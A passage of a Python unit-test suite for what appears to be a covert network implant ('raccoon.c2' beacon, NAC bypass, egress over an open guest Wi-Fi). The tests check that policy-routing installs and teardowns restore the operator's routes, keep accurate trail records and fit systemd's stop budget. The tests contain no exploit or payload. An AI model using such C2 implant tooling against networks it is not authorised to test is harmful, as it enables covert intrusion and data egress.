        # "every step the rung could have taken has been rolled back"
        # on the trail. This is the teardown path: `systemctl stop`, a
        # pulled box, any of the rung's own failures.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.kernel_addresses["10.77.0.9"] = 24
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertEqual(beacon._radio_displaced, theirs)

        # The operator puts a different route there while the rung is up.
        newer = "default via 10.88.0.9 dev wlan0"
        self.kernel_table_routes[:] = [newer]
        ran = self.radio(beacon)
        with self.assertLogs("raccoon.c2", level="WARNING") as logs:
            beacon.stop()

        joined = [" ".join(argv) for argv in ran]
        self.assertEqual([c for c in joined if "route replace" in c], [],
                         "the teardown took out a route it does not know: "
                         "%r" % (joined,))
        self.assertEqual(self.kernel_table_routes, [newer],
                         "the operator's newer route was destroyed by the "
                         "teardown")
        self.assertIn("nothing is replayed", "\n".join(logs.output))
        self.assertIsNotNone(beacon._radio_ledger(),
                             "the record of a displacement nothing has put "
                             "back was dropped")

    def test_the_teardowns_replay_does_go_out_over_this_rungs_own_route(
            self):
        # The **allow** state of that precondition, which nothing drove:
        # it has four -- the table could not be read, it is empty, it
        # holds this rung's own route, it holds something else -- and
        # only the last two were tested. The guard compared against a
        # name this method rebinds eighty lines down to a *list of
        # addresses*, so `str != list` was always true and the replay
        # was refused every time, while the warning and the answer both
        # said the table held "neither this rung's own route nor
        # nothing" about a route that was verbatim its own record's
        # `installed`. Measured on a real kernel.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.kernel_addresses["10.77.0.9"] = 24     # keeps their route alive
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        mine = beacon._radio_ledger()["installed"]
        self.assertEqual(self.kernel_table_routes, [mine],
                         "this test needs the rung's own route in the table")

        # **A second process**, which is where the comparison bites: it
        # finds its own route already in the table, so `already` is true
        # and `_radio_route` stays empty on purpose -- no `ip route
        # del`, and the route is therefore still there when the replay's
        # precondition reads the table. The ordinary teardown deletes
        # its own route first and reaches the replay with an empty
        # table, which is why nothing here noticed the comparison was
        # dead.
        # The state the comparison is for: the rung's own route is in
        # the table and this process did not put it there, so nothing
        # deletes it before the replay reads the table. That is a
        # process whose predecessor died and whose record was lost --
        # a wiped state directory, a moved `state_dir` -- and it is
        # reached by setting the two fields the method reads, because
        # the ordinary repeat now claims its own route and deletes it
        # first (which is what makes the table empty and the
        # comparison moot).
        second = self.beacon(tap=self.open_ssid())
        self.onboard(second)
        second._radio_displaced = theirs
        self.assertEqual(second._radio_route, "")
        self.assertEqual(self.kernel_table_routes, [mine])

        ran = self.radio(second)
        answer = second._radio_rollback(
            "wlan0", "192.168.9.42", "a step of this rung failed")

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip route replace table 100 %s" % theirs, joined,
                      "the replay was refused over this rung's own route: "
                      "%r" % (joined,))
        self.assertIn(theirs, self.kernel_table_routes,
                      "the operator's route was not put back")
        self.assertNotIn("not** put back", answer)
        self.assertIsNone(second._radio_ledger(),
                          "the record outlived the replay that used it")

    def test_a_repeat_claims_the_route_its_predecessor_installed(self):
        # `already` asked only this process's memory, so a fresh
        # process whose repeat found its predecessor's route already
        # there set `_radio_route` to `""` -- and then its own teardown
        # never deleted that route and the record was never retired. The
        # install's *displacement* attribution was given the record to
        # read; this one was not.
        first = self.beacon(tap=self.open_ssid())
        self.onboard(first)
        self.radio(first)
        self.assertNotIn("[error]", first._exec_egress("radio"))
        mine = first._radio_ledger()["installed"]

        second = self.beacon(tap=self.open_ssid())
        self.onboard(second)
        self.radio(second)
        self.assertNotIn("[error]", second._exec_egress("radio"))
        self.assertEqual(second._radio_route, mine,
                         "the repeat disowned a route the record "
                         "attributes to this rung")

        ran = self.radio(second)
        second.stop()

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip route del %s table 100" % mine, joined,
                      "the repeat's teardown left its predecessor's route: "
                      "%r" % (joined,))
        self.assertEqual(self.kernel_table_routes, [])
        self.assertIsNone(second._radio_ledger())

    def test_a_record_this_process_cannot_write_is_not_claimed_as_dropped(
            self):
        # `_way_out_write` logs a failure and returns, which it says
        # "costs the operator the trail and nothing else" -- true of
        # every other file this feature writes and not of this one. On a
        # read-only `/opt` or a full disk the give-up left the
        # displacement on record while its own sentence said the record
        # had been dropped, and `tries` never advanced: a three-start
        # bound that is no bound, with the same line at every start for
        # ever.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.kernel_addresses["10.77.0.9"] = 24
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        mine = beacon._radio_ledger()["installed"]
        self.kernel_table_routes[:] = [mine]

        self.radio(beacon, fail_at="ip route replace")
        with mock.patch.object(beacon, "_way_out_write", lambda *a, **k: None):
            with self.assertLogs("raccoon.c2", level="WARNING") as logs:
                _spec, _rolled, refused = beacon._radio_replay_ledger(True)

        self.assertIn("could not be brought up to date",
                      "\n".join(logs.output))
        self.assertIn("cannot write", refused,
                      "the sentence claims a count that is not on the disk: "
                      "%r" % refused)
        self.assertEqual(beacon._radio_ledger()["displaced"], theirs,
                         "this test needs the write to have been swallowed")

        # And the **give-up** arm, which is the one whose sentence was
        # flatly false: it said "the displacement is dropped after 3
        # starts" about a record it had not changed.
        record = beacon._radio_ledger()
        record["tries"] = _WAY_OUT_RADIO_ROUTE_TRIES - 1
        beacon._way_out_write("way_out_radio.route", record)
        self.radio(beacon, fail_at="ip route replace")
        with mock.patch.object(beacon, "_way_out_write", lambda *a, **k: None):
            _spec, _rolled, refused = beacon._radio_replay_ledger(True)

        self.assertIn("could not be dropped", refused,
                      "the record was claimed as dropped by a process that "
                      "cannot write it: %r" % refused)
        self.assertEqual(beacon._radio_ledger()["displaced"], theirs)

        # And the **shape-refusal** arms, in both replays: they threw
        # the write's answer away and said "the displacement is
        # dropped" regardless. `_radio_ledger_tried` got this ruling in
        # the same round and these two did not.
        for spec in ("nonsense", "default via 10.0.0.1 dev gone0"):
            with self.subTest(sweep=spec):
                record = beacon._radio_ledger()
                record["displaced"] = spec
                record.pop("tries", None)
                beacon._way_out_write("way_out_radio.route", record)
                self.radio(beacon)
                with mock.patch.object(beacon, "_way_out_write",
                                       lambda *a, **k: None):
                    _s, _r, refused = beacon._radio_replay_ledger(True)
                self.assertIn("could not be dropped", refused,
                              "the sweep claimed a drop this process could "
                              "not write: %r" % refused)

            with self.subTest(teardown=spec):
                # A fresh process, so the carry-forward fills the
                # in-memory displacement from the file -- which is the
                # path that gets an unreplayable spec to the teardown.
                # `beacon`'s own `_radio_displaced` is whatever its
                # first install found, and that is not this state.
                self.reset_kernel()
                later = self.beacon(tap=self.open_ssid())
                self.onboard(later)
                self.radio(later)
                self.assertNotIn("[error]", later._exec_egress("radio"))
                record = later._radio_ledger()
                record["displaced"] = spec
                record.pop("tries", None)
                later._way_out_write("way_out_radio.route", record)
                self.radio(later)
                self.assertNotIn("[error]", later._exec_egress("radio"))
                self.assertEqual(later._radio_displaced, spec)
                self.radio(later)
                with mock.patch.object(later, "_way_out_write",
                                       lambda *a, **k: None):
                    answer, _rolled = later._radio_rollback_report(
                        "wlan0", "192.168.9.42", "a step of this rung failed")
                self.assertIn("could not be dropped", answer,
                              "the teardown claimed a drop this process "
                              "could not write: %r" % answer)

    def test_a_teardown_that_cannot_read_an_address_still_names_the_table(
            self):
        # Four ways out of the rollback past the replay, and only the
        # last said anything about the table this rung writes to --
        # `held` was not even read on the other three. They return
        # `False`, so nothing was false, but these are the paths where
        # the kernel could not be asked something, which is when an
        # operator needs both facts rather than one.
        first = self.beacon(tap=self.open_ssid())
        self.onboard(first)
        self.radio(first)
        self.assertNotIn("[error]", first._exec_egress("radio"))
        mine = first._radio_ledger()["installed"]
        self.kernel_addresses["10.88.0.1"] = 24     # keeps the route alive
        self.assertIn(mine, self.kernel_table_routes)

        # A fresh process: no `_radio_route`, so no `ip route del`, so
        # the route is still there when the read-back fails.
        second = self.beacon(tap=self.open_ssid())
        self.onboard(second)
        self.radio(second, fail_at="ip -o addr show dev")
        answer, rolled = second._radio_rollback_report(
            "wlan0", "192.168.9.42", "a step of this rung failed")

        self.assertIn("cannot say that it is clean", answer,
                      "this test needs the address read-back to have "
                      "failed: %r" % answer)
        self.assertIn(mine, answer,
                      "a sentence that names what the kernel could not be "
                      "asked and not the route still in the table: %r"
                      % answer)
        self.assertFalse(rolled)

    def test_the_teardowns_replay_is_guarded_like_the_sweeps(self):
        # The sweep's replay got a shape check, an `nhid` ruling and a
        # device check; the teardown's, five screens up, got none of
        # them -- and `self._radio_displaced` is filled **from the
        # record** whenever the attempt displaced nothing of its own. So
        # the one durable, externally-writable input the sweep refuses
        # to hand to `ip route replace` unvalidated was handed over
        # here directly. One guard for the question now.
        for spec, says in (
                ("default via 10.0.0.1 dev gone0", "does not exist any more"),
                ("nonsense", "is not a shape"),
                ("local 10.0.0.0/8 dev lo", "is not a shape")):
            with self.subTest(spec=spec):
                beacon = self.beacon(tap=self.open_ssid())
                self.onboard(beacon)
                self.radio(beacon)
                self.assertNotIn("[error]", beacon._exec_egress("radio"))
                record = beacon._radio_ledger()
                record["displaced"] = spec
                beacon._way_out_write("way_out_radio.route", record)

                # A repeat, so the carry-forward fills the in-memory
                # ledger from the file -- which is the path that gets
                # the unvalidated spec to the kernel.
                self.radio(beacon)
                self.assertNotIn("[error]", beacon._exec_egress("radio"))
                self.assertEqual(beacon._radio_displaced, spec)

                ran = self.radio(beacon)
                with self.assertLogs("raccoon.c2", level="WARNING") as logs:
                    answer, rolled = beacon._radio_rollback_report(
                        "wlan0", "192.168.9.42", "a step of this rung failed")

                joined = [" ".join(argv) for argv in ran]
                self.assertEqual(
                    [c for c in joined if "route replace" in c], [],
                    "a spec the sweep would refuse was handed to the "
                    "kernel by the teardown: %r" % (joined,))
                self.assertIn(says, "\n".join(logs.output))
                self.assertIn("not put back", answer)
                self.assertFalse(rolled)
                self.assertEqual(beacon._radio_ledger()["displaced"], "",
                                 "a displacement nothing can replay is "
                                 "still claimed")
                self.reset_kernel()

    def test_the_teardown_puts_a_nexthop_object_route_back_by_its_id(self):
        # The sibling of the sweep's own `nhid` path: one guard, so both
        # replays strip the resolved legs and hand back the id.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default nhid 7 via 10.0.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.kernel_addresses["10.0.0.9"] = 24
        ran = self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        self.assertEqual(beacon._radio_displaced, theirs)
        del ran[:]

        beacon.stop()

        joined = [" ".join(argv) for argv in ran]
        self.assertIn("ip route replace table 100 default nhid 7", joined,
                      "the teardown dropped a route one command could put "
                      "back: %r" % (joined,))
        self.assertIsNone(beacon._radio_ledger())

    def test_only_the_two_commands_that_wait_keep_the_long_deadline(self):
        # `_radio_run` decides the deadline from the command name, and
        # the whole point of the split is *which* names: `dhclient -r`
        # talks to a DHCP server and `iw ... disconnect` to a driver, so
        # cutting either to 5 s would end a legitimate release or
        # disassociation early. Every `ip` reads or writes a kernel
        # table -- measured under 32 competing netlink readers and CPU
        # spinners, worst case 0.095 s. The mutation that drops
        # `dhclient` from the long list survived until this existed.
        beacon = self.beacon(tap=self.open_ssid())
        for argv, expected in (
                (["dhclient", "-r", "-cf", "/dev/null"],
                 beacon._RADIO_TIMEOUT),
                (["dhclient", "-1", "-cf", "/dev/null"],
                 beacon._RADIO_TIMEOUT),
                (["iw", "dev", "wlan0", "disconnect"],
                 beacon._RADIO_TIMEOUT),
                (["iw", "dev", "wlan0", "scan"], beacon._RADIO_TIMEOUT),
                (["ip", "rule", "del", "from", "10.0.0.1"],
                 beacon._RADIO_KERNEL_TIMEOUT),
                (["ip", "addr", "del", "10.0.0.1/24", "dev", "wlan0"],
                 beacon._RADIO_KERNEL_TIMEOUT),
                (["ip", "route", "show", "table", "100"],
                 beacon._RADIO_KERNEL_TIMEOUT),
                (["ip", "link", "set", "wlan0", "down"],
                 beacon._RADIO_KERNEL_TIMEOUT),
                (["/usr/sbin/dhclient", "-r"], beacon._RADIO_TIMEOUT),
                (["/sbin/dhclient", "-1"], beacon._RADIO_TIMEOUT),
                (["/usr/sbin/iw", "dev", "wlan0", "disconnect"],
                 beacon._RADIO_TIMEOUT),
                (["/usr/bin/ip", "rule", "del", "from", "10.0.0.1"],
                 beacon._RADIO_KERNEL_TIMEOUT),
                (["/usr/sbin/ip", "addr", "del", "10.0.0.1/24"],
                 beacon._RADIO_KERNEL_TIMEOUT),
                ([], beacon._RADIO_KERNEL_TIMEOUT)):
            with self.subTest(argv=" ".join(argv) or "(empty)"):
                self.assertEqual(
                    type(beacon)._radio_deadline(argv), expected,
                    "%r should get %d s" % (argv, expected))
        self.assertNotEqual(beacon._RADIO_TIMEOUT,
                            beacon._RADIO_KERNEL_TIMEOUT,
                            "the two deadlines are the same, so this test "
                            "cannot tell them apart")

    def test_the_real_radio_run_applies_the_rule_it_states(self):
        # Every other test in this file replaces `_radio_run` with a
        # fake, so nothing exercised the real one -- and replacing its
        # `timeout = self._radio_deadline(argv)` with a flat
        # `self._RADIO_TIMEOUT` survived all 199 of them. The rule was
        # pinned at the reader and unpinned at its only caller, which is
        # the species this review keeps finding one layer up.
        #
        # So this drives the real `_radio_run` and reads the deadline
        # off `subprocess.run` itself.
        beacon = self.beacon(tap=self.open_ssid())
        seen = []

        class Done(object):
            returncode = 0
            stdout = ""
            stderr = ""

        def record(argv, **kwargs):
            seen.append((list(argv), kwargs.get("timeout")))
            return Done()

        with mock.patch.object(beacon_mod.subprocess, "run", record):
            for argv in (["dhclient", "-r", "wlan0"],
                         ["/usr/sbin/dhclient", "-1", "wlan0"],
                         ["iw", "dev", "wlan0", "disconnect"],
                         ["ip", "rule", "del", "from", "10.0.0.1"],
                         ["ip", "route", "show", "table", "100"]):
                beacon._radio_run(list(argv))

        for argv, timeout in seen:
            with self.subTest(argv=" ".join(argv)):
                self.assertEqual(
                    timeout, type(beacon)._radio_deadline(argv),
                    "`_radio_run` did not hand `subprocess.run` the "
                    "deadline its own rule gives %r" % (argv,))
        self.assertEqual(
            [timeout for _argv, timeout in seen],
            [beacon._RADIO_TIMEOUT, beacon._RADIO_TIMEOUT,
             beacon._RADIO_TIMEOUT, beacon._RADIO_KERNEL_TIMEOUT,
             beacon._RADIO_KERNEL_TIMEOUT],
            "the deadlines reaching the kernel are not the two the rule "
            "names: %r" % (seen,))

    def test_the_rollbacks_worst_case_fits_the_units_stop_budget(self):
        # The teardown's cost grows with the addresses on the radio --
        # two commands per candidate -- and at `_RADIO_TIMEOUT` the
        # worst case passed `raccoon-implant.service`'s
        # `TimeoutStopSec` at four addresses, where systemd SIGKILLs
        # mid-rollback and the `event: rollback` trail line is never
        # written. Held against the unit file so the two cannot drift.
        #
        # **Four dimensions, not one.** The previous version swept only
        # N and seeded `192.168.9.40+i` while calling the rollback with
        # `192.168.9.42`, so from N=3 the argument was *inside* the
        # seeded set and one candidate pair disappeared: the fixture was
        # cheaper than the field by construction, and the stated formula
        # was violated at every N on two dimensions the sweep did not
        # have. A review measured it; this reproduces it. The three the
        # sweep gained:
        #
        #   * a route displaced into table 100, which the rollback has
        #     ~100 lines of code and comment about;
        #   * addresses the rollback's own argument is **not** among,
        #     which is the ordinary case -- the argument is the lease's
        #     address and the others are whatever the kernel still has;
        #   * a lease that landed somewhere else, which `beacon.py`
        #     calls an ordinary repeat and the fixture has a helper for.
        #
        # Measured, as `worst + 101` against the 600 s budget: the
        # cliff is between N=37 (596 s) and N=38 (606 s). The unit
        # named **38**, one past the edge.
        import re

        unit = (REPO_ROOT / "services"
                / "raccoon-implant.service").read_text()
        budget = int(re.search(r"^TimeoutStopSec=(\d+)", unit,
                               re.MULTILINE).group(1))
        # The other two components of the same teardown, from the unit's
        # own comment: `nac_bypass.stop()` at ~100 s and the bridge at
        # ~1 s.
        siblings = 101

        def measure(addresses, displaced, disjoint, lease_elsewhere):
            """One rollback's summed deadlines, on a **fresh** beacon.

            Fresh per case, because the first rollback is the only one
            the field sees: reusing one across the sweep consumed the
            lease and the kill-switch route, so the recorded sum *fell*
            as N rose -- 90 s under the real cost at N=4. A "worst case"
            that decreases with N is the tell.
            """
            self.reset_kernel()
            beacon = self.beacon(tap=self.open_ssid())
            self.onboard(beacon)
            if lease_elsewhere:
                self.radio(beacon,
                           lease=self.a_lease(address="192.168.9.200"))
            else:
                self.radio(beacon)
            self.assertNotIn("[error]", beacon._exec_egress("radio"))
            self.kernel_addresses.clear()
            self.kernel_rules[:] = []
            # `100 + i` for the disjoint case, so the rollback's
            # argument (`192.168.9.42`) is not among them and every
            # candidate costs its own pair.
            base = 100 if disjoint else 40
            for index in range(addresses):
                address = "192.168.9.%d" % (base + index)
                self.kernel_addresses[address] = 24
                self.kernel_rules.append((address, "100", "29999"))
            if displaced:
                self.kernel_table_routes.append(
                    "10.9.9.0/24 via 192.168.9.1 dev wlan0")
                self.kernel_table_used = True
            ran = self.radio(beacon)
            del self.radio_timeouts[:]
            beacon._radio_rollback_report(
                "wlan0", "192.168.9.42", "measuring the worst case")
            cost = float(sum(timeout for _argv, timeout
                             in self.radio_timeouts))
            del ran[:]
            return cost, beacon

        shapes = ((0, 0, 0), (1, 0, 0), (0, 1, 0), (1, 1, 1))

        def worst_measured(addresses):
            return max(measure(addresses, *shape)[0] for shape in shapes)

        beacon = None
        for addresses in (0, 1, 2, 4, 8, 15, 16, 22):
            for displaced, disjoint, lease_elsewhere in shapes:
                with self.subTest(addresses=addresses, displaced=displaced,
                                  disjoint=disjoint,
                                  lease_elsewhere=lease_elsewhere):
                    worst, beacon = measure(addresses, displaced, disjoint,
                                            lease_elsewhere)
                    self.assertLess(
                        worst + siblings, budget,
                        "the rollback's worst case with %d address(es) is "
                        "%.0f s and the unit allows %d s for three "
                        "components, so systemd kills it mid-teardown"
                        % (addresses, worst, budget))
                    # **And the formula the unit states**, not only an
                    # inequality at a few convenient points: three
                    # earlier versions of that comment were wrong, all
                    # of them low, and the number was pinned while the
                    # arithmetic was prose.
                    #
                    # 13 + 2N short commands is the ceiling: eleven
                    # fixed, two per address, and two more when the
                    # lease landed elsewhere or a route was displaced.
                    self.assertLessEqual(
                        worst, 2 * beacon._RADIO_TIMEOUT
                        + (13 + 2 * addresses)
                        * beacon._RADIO_KERNEL_TIMEOUT,
                        "the rollback costs more than `125 + 10N`, which "
                        "is what %s states"
                        % (REPO_ROOT / "services"
                           / "raccoon-implant.service"))
        self.assertIn("125 + 10N", unit,
                      "the unit no longer states the formula this test "
                      "holds it to")
        # **And it states it the same way in both places.** The unit
        # carries the figure twice -- once on the rollback's own summand
        # line, once in the sum of the three components -- and only the
        # second was pinned, so a mutation that left the summand line
        # saying `~115 s + 10N` while the sum said `125 + 10N` survived.
        # A file that states one number twice and disagrees with itself
        # is worse than one that states it once.
        fixed = 2 * 30 + 13 * 5
        figures = re.findall(r"(\d+) s \+ 10N", unit) + \
            re.findall(r"^# (\d+) \+ 10N", unit, re.MULTILINE)
        self.assertTrue(figures, "the unit states no `... + 10N` figure")
        self.assertEqual(
            sorted(set(figures)), [str(fixed)],
            "the unit states more than one constant for the same cost, or "
            "a constant other than the measured %d: %r" % (fixed, figures))

        # **The ceiling is derived, not read back from a literal this
        # test also wrote.** The previous version set `ceiling = 38` and
        # then asserted the unit said 38, so both sides could move
        # together -- which is the species the clamp-triple test twelve
        # lines away exists to close, applied to the rows and not to the
        # ceiling in the same commit. Here the number comes from the
        # measurement and the unit is held to it.
        bound = (lambda n: 2 * 30 + (13 + 2 * n) * 5)
        ceiling = max(n for n in range(0, 400)
                      if bound(n) + siblings < budget)
        self.assertIn(
            "up to **%d**" % ceiling, unit,
            "the unit states a different ceiling than the %d this "
            "measurement derives" % ceiling)
        # And it really is the edge: one more address is outside.
        self.assertGreaterEqual(
            bound(ceiling + 1) + siblings, budget,
            "%d addresses still fit, so %d is not the ceiling"
            % (ceiling + 1, ceiling))
        # Measured at the edge rather than only computed, because the
        # bound above is this test's own arithmetic.
        self.assertLess(worst_measured(ceiling) + siblings, budget,
                        "the derived ceiling does not survive measurement")
        self.assertGreaterEqual(
            worst_measured(ceiling + 1) + siblings, budget,
            "one past the derived ceiling still fits, so the formula is "
            "looser than the code")

    def test_a_teardown_that_leaves_its_own_route_is_not_a_clean_one(self):
        # The sentence read back the addresses and the rules and then
        # said "every step has been rolled back" without looking in the
        # table it writes to -- so a `del` the kernel refused, or one
        # that never ran because `ip` was off a unit's PATH, left
        # `default via <a guest AP's gateway>` in the operator's policy
        # table under a clean answer with `rolled` true: rung 4 was told
        # the radio rung had gone first, and the trail said the teardown
        # finished. The startup sweep was given this ruling and the
        # teardown -- the path that runs on every restart -- was not.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        mine = beacon._radio_route
        self.assertIn(mine, self.kernel_table_routes)
        # An operator's own address on the radio, so the kernel does not
        # take this rung's route itself when the leased one comes off.
        self.kernel_addresses["10.88.0.1"] = 24

        self.radio(beacon, fail_at="ip route del")
        answer, rolled = beacon._radio_rollback_report(
            "wlan0", "192.168.9.42", "a step of this rung failed")

        self.assertIn(mine, self.kernel_table_routes,
                      "this test needs the `del` to have been refused")
        self.assertFalse(rolled,
                         "a teardown that left this rung's own route in the "
                         "operator's table reported a clean rollback")
        self.assertIn("still holds", answer)
        self.assertIn(mine, answer,
                      "the route left behind is not named in the sentence "
                      "that goes on the trail: %r" % answer)
        # **And the sentence does not open by denying its own verdict.**
        # It always led with "Every step the rung could have taken has
        # been rolled back" and appended the table clause, so this read
        # "Every step ... has been rolled back ... But table 100 still
        # holds `<this rung's route>`, so it is **not** clean" -- which
        # contradicts itself in its first ten words, and rung 4 quotes
        # it verbatim on the trail at the moment of the one irreversible
        # move.
        self.assertNotIn("Every step the rung could have taken has been "
                         "rolled back", answer,
                         "the sentence opens by claiming the opposite of "
                         "its own verdict: %r" % answer)
        self.assertIn("Not every step", answer)

    def test_a_teardown_that_cannot_read_the_table_keeps_the_record(self):
        # The guard on the retirement: `None` is "could not be asked",
        # and retiring the record on it would drop the one thing that
        # tells a later install this rung's own route from an
        # operator's. Nothing drove it.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        record = beacon._radio_ledger()
        self.assertIsNotNone(record)
        self.assertEqual(record["displaced"], "",
                         "this test is about the retirement, which only "
                         "runs when there is nothing to put back")

        self.radio(beacon, fail_at="ip route show table")
        answer, rolled = beacon._radio_rollback_report(
            "wlan0", "192.168.9.42", "a step of this rung failed")

        self.assertIsNotNone(
            beacon._radio_ledger(),
            "the record was retired on a reading nobody could take")
        self.assertFalse(rolled,
                         "a teardown that could not read the table it "
                         "writes to said it was clean")
        self.assertIn("could not be read", answer)

    def test_a_sweep_that_will_not_replay_says_so_on_the_trail(self):
        # The refusals were in the log and the trail line carried
        # `outcome: ""` -- so a trail read after a deployment showed a
        # sweep that did not finish and said nothing about what it would
        # not do. Both shapes of refusal: a table that has moved on, and
        # a record that can never come true.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.kernel_addresses["10.77.0.9"] = 24
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))
        # An operator's newer route, so the sweep refuses to replay.
        self.kernel_table_routes[:] = ["default via 10.88.0.9 dev wlan0"]

        restarted = self.beacon(tap=self.open_ssid())
        self.onboard(restarted)
        self.radio(restarted)
        restarted._way_out_sweep_radio()

        swept = [entry for entry in self.trail(restarted)
                 if entry.get("event") == "sweep"][-1]
        self.assertFalse(swept["rolled"])
        self.assertIn("not** put back", swept["outcome"],
                      "the trail line says nothing about what the sweep "
                      "would not do: %r" % (swept,))
        self.assertIn("kept for 2 more start(s)", swept["outcome"],
                      "the line does not say what became of the record: %r"
                      % (swept,))

        # And a record that cannot come true, whose consequence is the
        # other one: the displacement is dropped.
        again = self.beacon(tap=self.open_ssid())
        self.onboard(again)
        self.radio(again)
        self.assertNotIn("[error]", again._exec_egress("radio"))
        record = again._radio_ledger()
        record["displaced"] = "nonsense"
        again._way_out_write("way_out_radio.route", record)
        self.kernel_table_routes[:] = [record["installed"]]

        third = self.beacon(tap=self.open_ssid())
        self.onboard(third)
        self.radio(third)
        third._way_out_sweep_radio()

        swept = [entry for entry in self.trail(third)
                 if entry.get("event") == "sweep"][-1]
        self.assertIn("is not a shape", swept["outcome"])
        self.assertIn("displacement is dropped", swept["outcome"])

        # **And the terminal state**, which is the last thing the trail
        # ever says about an operator's lost route and was pinned by
        # nothing: a contradictory clause -- "kept for 0 more start(s)"
        # at the moment the displacement is dropped -- passed the whole
        # module. The other arm's wording is asserted above; this is the
        # one that ends.
        fourth = self.beacon(tap=self.open_ssid())
        self.onboard(fourth)
        ours = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [ours]
        self.kernel_addresses["10.77.0.9"] = 24
        self.radio(fourth)
        self.assertNotIn("[error]", fourth._exec_egress("radio"))
        mine = fourth._radio_ledger()["installed"]

        outcomes = []
        for start in (1, 2, 3):
            later = self.beacon(tap=self.open_ssid())
            self.onboard(later)
            self.kernel_table_routes[:] = [mine]
            self.radio(later, fail_at="ip route replace")
            later._way_out_sweep_radio()
            outcomes.append([entry for entry in self.trail(later)
                             if entry.get("event") == "sweep"][-1]["outcome"])

        self.assertIn("kept for 2 more start(s)", outcomes[0])
        self.assertIn("kept for 1 more start(s)", outcomes[1])
        self.assertIn("dropped after 3 starts", outcomes[2],
                      "the last thing the trail says about the route is "
                      "not that it was given up on: %r" % (outcomes[2],))

    def test_a_refused_replay_still_reports_what_the_kernel_holds(self):
        # The refusal used to `return` above the read-back -- and this
        # method's closing argument is that the exit status is the wrong
        # question and the right one is what the kernel has afterwards.
        # So the sentence said "the rollback ran every step it could"
        # with the leased address still configured and its lease
        # released: a duplicate address on an open network, which three
        # screens of comments here are about.
        beacon = self.beacon(tap=self.open_ssid())
        self.onboard(beacon)
        theirs = "default via 10.77.0.1 dev wlan0"
        self.kernel_table_routes[:] = [theirs]
        self.kernel_addresses["10.77.0.9"] = 24
        self.radio(beacon)
        self.assertNotIn("[error]", beacon._exec_egress("radio"))

        # The table has moved on, so the replay is refused; and the
        # kernel will not take the address off either.
        self.kernel_table_routes[:] = ["default via 10.88.0.9 dev wlan0"]
        self.radio(beacon, fail_at="ip addr del")
        answer = beacon._radio_rollback(
            "wlan0", "192.168.9.42", "a step of this rung failed")

        self.assertIn("192.168.9.42", answer,
                      "the address this rollback could not take off is not "
                      "in the sentence that goes on the trail: %r" % answer)
        self.assertIn("not** put back", answer,
                      "the refusal to replay is not in the sentence either")

    def test_a_non_unicast_default_is_a_route_this_install_displaces(self):
        # `ip route show` prints a non-unicast route with its **type**
        # first -- `blackhole default`, `unreachable default`, `prohibit
        # default`, `throw default` -- and all four share the key this
        # install writes: measured on a real kernel, `ip route add
        # default via X ... table 100` beside one answers `File exists`
        # and `replace` destroys it. A fail-closed policy table is the
        # commonest reason to *have* table 100, and this reader skipped
        # the one route the install was about to take out: the
        # kill-switch gone, the record saying nothing was displaced, the
        # operator's rule falling through to `main` -- the tapped port
        # -- and the trail saying the rung rolled back cleanly.
        for kind in ("blackhole", "unreachable", "prohibit", "throw"):
            with self.subTest(kind=kind):
                theirs = "%s default" % kind
                beacon = self.beacon(tap=self.open_ssid())
                self.onboard(beacon)
                self.kernel_table_routes[:] = [theirs]
                self.radio(beacon)
                self.assertNotIn("[error]", beacon._exec_egress("radio"))

                self.assertEqual(beacon._radio_displaced, theirs,
                                 "an operator's fail-closed default was "
                                 "destroyed with nothing recording it: %r"
                                 % (beacon._radio_displaced,))

                beacon.stop()

                self.assertIn(theirs, self.kernel_table_routes,
                              "the kill-switch was not put back: %r"
                              % (self.kernel_table_routes,))
                del self.kernel_table_routes[:]
                del self.kernel_rules[:]
                self.kernel_addresses.clear()

    def test_every_type_word_the_kernel_prints_is_a_route_in_this_key(self):
        # `ip route show` prints a typed route with the **type first**,
        # so a reader testing the first word for `default` sees none of
        # them -- and all eight are in the same key as this rung's own
        # route. Measured with each in table 100 and `ip route add
        # default via X dev Y table 100` beside it: `local` and the four
        # fail-closed types answer `File exists` and are **destroyed**
        # by `replace`; `broadcast`, `anycast` and `multicast` answer
        # `Nexthop has invalid gateway` and stop the install instead.
        #
        # `local default dev lo` is the one that matters most: it is the
        # canonical TPROXY recipe, in every transparent-proxy guide
        # there is, and the rung silently destroyed it while recording
        # that nothing had been displaced.
        destroyed = ("local", "blackhole", "unreachable", "prohibit",
                     "throw")
        for kind in destroyed:
            with self.subTest(destroyed=kind):
                theirs = ("%s default" % kind if kind != "local"
                          else "local default dev lo scope host")
                beacon = self.beacon(tap=self.open_ssid())
                self.onboard(beacon)
                self.kernel_table_routes[:] = [theirs]
                ran = self.radio(beacon)
                self.assertNotIn("[error]", beacon._exec_egress("radio"))

                self.assertEqual(beacon._radio_displaced, theirs,
                                 "an operator's `%s` default was destroyed "
                                 "with nothing recording it: %r"
                                 % (kind, beacon._radio_displaced))
                # **The install took it out**, which is the half the
                # fixture got wrong for `local` and is what makes the
                # assertion below mean "put back" rather than "never
